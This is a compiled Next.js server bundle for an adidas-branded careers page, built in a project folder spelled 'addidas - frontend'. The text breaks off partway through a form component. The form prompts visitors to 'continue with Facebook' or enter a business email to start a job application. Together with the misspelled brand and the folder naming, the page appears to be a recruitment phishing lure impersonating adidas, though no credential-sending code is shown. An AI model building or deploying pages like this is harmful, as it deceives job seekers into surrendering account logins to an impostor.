var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
;
;
const AnimatedNumber = ({ end, duration = 2000, color })=>{
    const [count, setCount] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(0);
    const [hasAnimated, setHasAnimated] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const elementRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        const observer = new IntersectionObserver((entries)=>{
            if (entries[0].isIntersecting && !hasAnimated) {
                setHasAnimated(true);
                const startTime = Date.now();
                const animate = ()=>{
                    const currentTime = Date.now();
                    const elapsed = currentTime - startTime;
                    const progress = Math.min(elapsed / duration, 1);
                    const easeOutQuart = 1 - Math.pow(1 - progress, 4);
                    const current = Math.floor(easeOutQuart * end);
                    setCount(current);
                    if (progress < 1) {
                        requestAnimationFrame(animate);
                    }
                };
                animate();
            }
        }, {
            threshold: 0.1
        });
        if (elementRef.current) {
            observer.observe(elementRef.current);
        }
        return ()=>{
            if (elementRef.current) {
                observer.unobserve(elementRef.current);
            }
        };
    }, [
        end,
        duration,
        hasAnimated
    ]);
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
        ref: elementRef,
        style: {
            color
        },
        children: count
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
        lineNumber: 48,
        columnNumber: 5
    }, ("TURBOPACK compile-time value", void 0));
};
const Footer = ()=>{
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("footer", {
        className: "bg-[#111] text-white py-8 sm:py-12 md:py-32",
        style: {
            fontFamily: 'var(--body-regular)'
        },
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
            className: "max-w-[1440px] mx-auto px-4 sm:px-6 md:px-8 lg:px-12",
            children: [
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "border-t border-white mb-8 sm:mb-32"
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                    lineNumber: 59,
                    columnNumber: 13
                }, ("TURBOPACK compile-time value", void 0)),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "mb-12 sm:mb-16 md:mb-20 font-[probold]",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("h2", {
                            className: "text-2xl sm:text-3xl md:text-4xl lg:text-5xl font-bold leading-tight mb-8 sm:mb-12",
                            children: [
                                "WE CURRENTLY HAVE ",
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(AnimatedNumber, {
                                    end: 1038,
                                    color: "#e63f3f"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 63,
                                    columnNumber: 35
                                }, ("TURBOPACK compile-time value", void 0)),
                                " ",
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                    style: {
                                        color: '#e63f3f'
                                    },
                                    children: "OPEN POSITIONS"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 63,
                                    columnNumber: 81
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("br", {}, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 64,
                                    columnNumber: 17
                                }, ("TURBOPACK compile-time value", void 0)),
                                "ACROSS ",
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(AnimatedNumber, {
                                    end: 317,
                                    color: "#2ada71"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 65,
                                    columnNumber: 24
                                }, ("TURBOPACK compile-time value", void 0)),
                                " ",
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                    style: {
                                        color: '#2ada71'
                                    },
                                    children: "LOCATIONS"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 65,
                                    columnNumber: 69
                                }, ("TURBOPACK compile-time value", void 0)),
                                " SPREAD OVER ",
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(AnimatedNumber, {
                                    end: 50,
                                    color: "#0080fe"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 65,
                                    columnNumber: 133
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("br", {}, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 66,
                                    columnNumber: 17
                                }, ("TURBOPACK compile-time value", void 0)),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                    style: {
                                        color: '#0080fe'
                                    },
                                    children: "COUNTRIES"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 67,
                                    columnNumber: 17
                                }, ("TURBOPACK compile-time value", void 0)),
                                " ORGANIZED IN ",
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(AnimatedNumber, {
                                    end: 22,
                                    color: "#ede734"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 67,
                                    columnNumber: 82
                                }, ("TURBOPACK compile-time value", void 0)),
                                " ",
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
                                    style: {
                                        color: '#ede734'
                                    },
                                    children: "TEAMS"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 67,
                                    columnNumber: 126
                                }, ("TURBOPACK compile-time value", void 0)),
                                "."
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 62,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "#form",
                            className: "inline-flex items-center gap-3 font-[bold] px-6 sm:px-8 py-3 sm:py-3 text-white font-bold text-sm sm:text-[13px] uppercase tracking-wider hover:opacity-90 transition-opacity",
                            style: {
                                backgroundColor: '#fc4237'
                            },
                            children: [
                                "VIEW ALL JOB OPENINGS",
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("svg", {
                                    width: "18",
                                    height: "18",
                                    viewBox: "0 0 20 20",
                                    fill: "none",
                                    xmlns: "http://www.w3.org/2000/svg",
                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("path", {
                                        d: "M7.5 15L12.5 10L7.5 5",
                                        stroke: "currentColor",
                                        strokeWidth: "2",
                                        strokeLinecap: "round",
                                        strokeLinejoin: "round"
                                    }, void 0, false, {
                                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                        lineNumber: 77,
                                        columnNumber: 19
                                    }, ("TURBOPACK compile-time value", void 0))
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                    lineNumber: 76,
                                    columnNumber: 17
                                }, ("TURBOPACK compile-time value", void 0))
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 70,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0))
                    ]
                }, void 0, true, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                    lineNumber: 61,
                    columnNumber: 13
                }, ("TURBOPACK compile-time value", void 0)),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "mb-8 sm:mb-12",
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                        className: "text-base sm:text-lg md:text-xl font-bold uppercase tracking-wide font-[probold]",
                        children: "THROUGH SPORT, WE HAVE THE POWER TO CHANGE LIVES"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                        lineNumber: 83,
                        columnNumber: 15
                    }, ("TURBOPACK compile-time value", void 0))
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                    lineNumber: 82,
                    columnNumber: 13
                }, ("TURBOPACK compile-time value", void 0)),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "flex gap-3 mb-8 sm:mb-12",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "https://www.linkedin.com/company/adidas/",
                            target: "_blank",
                            rel: "noopener noreferrer",
                            "aria-label": "LinkedIn",
                            className: "rounded-full  flex items-center justify-center hover:opacity-80 transition-opacity",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("img", {
                                src: "/Images/icon-li.svg",
                                alt: "LinkedIn",
                                className: "w-5 h-5 sm:w-8 sm:h-8"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                lineNumber: 96,
                                columnNumber: 17
                            }, ("TURBOPACK compile-time value", void 0))
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 89,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "https://www.instagram.com/adidascareers/",
                            target: "_blank",
                            rel: "noopener noreferrer",
                            "aria-label": "Instagram",
                            className: "rounded-full flex items-center justify-center hover:opacity-80 transition-opacity",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("img", {
                                src: "/Images/icon-instagram.svg",
                                alt: "Instagram",
                                className: "w-5 h-5 sm:w-8 sm:h-8"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                lineNumber: 105,
                                columnNumber: 17
                            }, ("TURBOPACK compile-time value", void 0))
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 98,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "https://www.facebook.com/adidascareers",
                            target: "_blank",
                            rel: "noopener noreferrer",
                            "aria-label": "Facebook",
                            className: "rounded-full flex items-center justify-center hover:opacity-80 transition-opacity",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("img", {
                                src: "/Images/icon-fb.svg",
                                alt: "Facebook",
                                className: "w-5 h-5 sm:w-8 sm:h-8"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                lineNumber: 114,
                                columnNumber: 17
                            }, ("TURBOPACK compile-time value", void 0))
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 107,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "https://youtube.com/watch?v=docyKKnbc-s&list=PLM-bRdh5zDg-EfoaqwUIoAE7HmF4Opg1I/",
                            target: "_blank",
                            rel: "noopener noreferrer",
                            "aria-label": "YouTube",
                            className: "rounded-full flex items-center justify-center hover:opacity-80 transition-opacity",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("img", {
                                src: "/Images/icon-youtube.svg",
                                alt: "YouTube",
                                className: "w-5 h-5 sm:w-8 sm:h-8"
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                                lineNumber: 123,
                                columnNumber: 17
                            }, ("TURBOPACK compile-time value", void 0))
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 116,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0))
                    ]
                }, void 0, true, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                    lineNumber: 88,
                    columnNumber: 13
                }, ("TURBOPACK compile-time value", void 0)),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "flex flex-wrap gap-3 md:gap-8 mb-1 text-xs font-[regular]",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "#",
                            className: "text-white hover:!underline",
                            children: "adidas AG"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 128,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "#",
                            className: "text-white hover:!underline",
                            children: "Imprint"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 129,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "#",
                            className: "text-white hover:!underline",
                            children: "Legal Notice"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 130,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "#",
                            className: "text-white hover:!underline",
                            children: "Privacy Notice"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 131,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                            href: "#",
                            className: "text-white hover:!underline",
                            children: "Job XML-Feed"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                            lineNumber: 132,
                            columnNumber: 15
                        }, ("TURBOPACK compile-time value", void 0))
                    ]
                }, void 0, true, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                    lineNumber: 127,
                    columnNumber: 13
                }, ("TURBOPACK compile-time value", void 0)),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                    className: "text-xs text-white font-[regular]",
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                        children: "© 2024 adidas. All Rights Reserved."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                        lineNumber: 136,
                        columnNumber: 15
                    }, ("TURBOPACK compile-time value", void 0))
                }, void 0, false, {
                    fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
                    lineNumber: 135,
                    columnNumber: 13
                }, ("TURBOPACK compile-time value", void 0))
            ]
        }, void 0, true, {
            fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
            lineNumber: 57,
            columnNumber: 9
        }, ("TURBOPACK compile-time value", void 0))
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/frriSpecific/Footer.js",
        lineNumber: 56,
        columnNumber: 5
    }, ("TURBOPACK compile-time value", void 0));
};
const __TURBOPACK__default__export__ = Footer;
}),
"[project]/Desktop/addidas - frontend/components/ui/LoadingSpinner.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/styled-components [external] (styled-components, cjs)");
;
;
;
const Spinner = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "LoadingSpinner__Spinner",
    componentId: "sc-fd088900-0"
})`
  width: 12px;
  height: 12px;
  border: 2px solid currentColor;
  border-bottom-color: transparent;
  border-radius: 50%;
  display: inline-block;
  box-sizing: border-box;
  animation: rotation 1s linear infinite;
  margin-right: 6px;

  @keyframes rotation {
    0% {
      transform: rotate(0deg);
    }
    100% {
      transform: rotate(360deg);
    }
  }
`;
const LoadingSpinner = ({ size = "12px", className = "" })=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(Spinner, {
        style: {
            width: size,
            height: size
        },
        className: className
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/ui/LoadingSpinner.js",
        lineNumber: 26,
        columnNumber: 3
    }, ("TURBOPACK compile-time value", void 0));
const __TURBOPACK__default__export__ = LoadingSpinner;
}),
"[project]/Desktop/addidas - frontend/components/common/ActualForm.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/image.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$ui$2f$LoadingSpinner$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/components/ui/LoadingSpinner.js [ssr] (ecmascript)");
;
;
;
;
function ActualForm({ BusinessEmail, setBusinessEmail, BusinessEmailError, handleContinueWithEmail, NextStep, FacebookLogo, isLoading, loadingType }) {
    const isFacebookLoading = isLoading && loadingType === "facebook";
    const isEmailLoading = isLoading && loadingType === "email";
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
        className: "md:w-1/2 bg-gray-50 text-gray-900 justify-center mb-5 mt-5 flex flex-col gap-4 md:gap-5 w-full rounded-xl shadow-lg p-6 md:p-10 border border-gray-200",
        children: [
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                className: "flex flex-col gap-4 text-center",
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("h2", {
                        className: "text-2xl md:text-3xl font-medium text-gray-900 m-0 px-1 sm:px-0 leading-tight",
                        children: "Thank You for Your Interest!"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                        lineNumber: 21,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                        className: "text-gray-700 text-lg m-0 font-light",
                        children: "Career Opportunity Application"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                        lineNumber: 24,
                        columnNumber: 9
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("p", {
                        className: "text-gray-600 text-sm m-0 px-1 sm:px-0 leading-relaxed",
                        children: "We appreciate your interest in joining our team. By continuing with Facebook or email below, you'll begin the application process for this exciting opportunity to help elevate our company's presence and connect with our passionate community worldwide."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                        lineNumber: 27,
                        columnNumber: 9
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/common/ActualForm.js",
                lineNumber: 20,
                columnNumber: 7
            }, this),
            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("button", {
                onClick: ()=>!isLoading && NextStep("User clicked continue with Facebook"),
                disabled: isLoading,
                className: `bg-white border border-gray-300 w-[95%] md:w-[80%] mx-auto text-gray-800 text-sm font-medium py-3 md:py-4 px-4 rounded-lg flex items-center justify-center gap-3 cursor-pointer transition-all duration-200 ease-in-out min-h-[48px] md:min-h-[52px] ${isLoading ? "opacity-60 cursor-not-allowed" : "hover:bg-gray-100 hover:border-gray-400 hover:shadow-md"}`,
                children: [
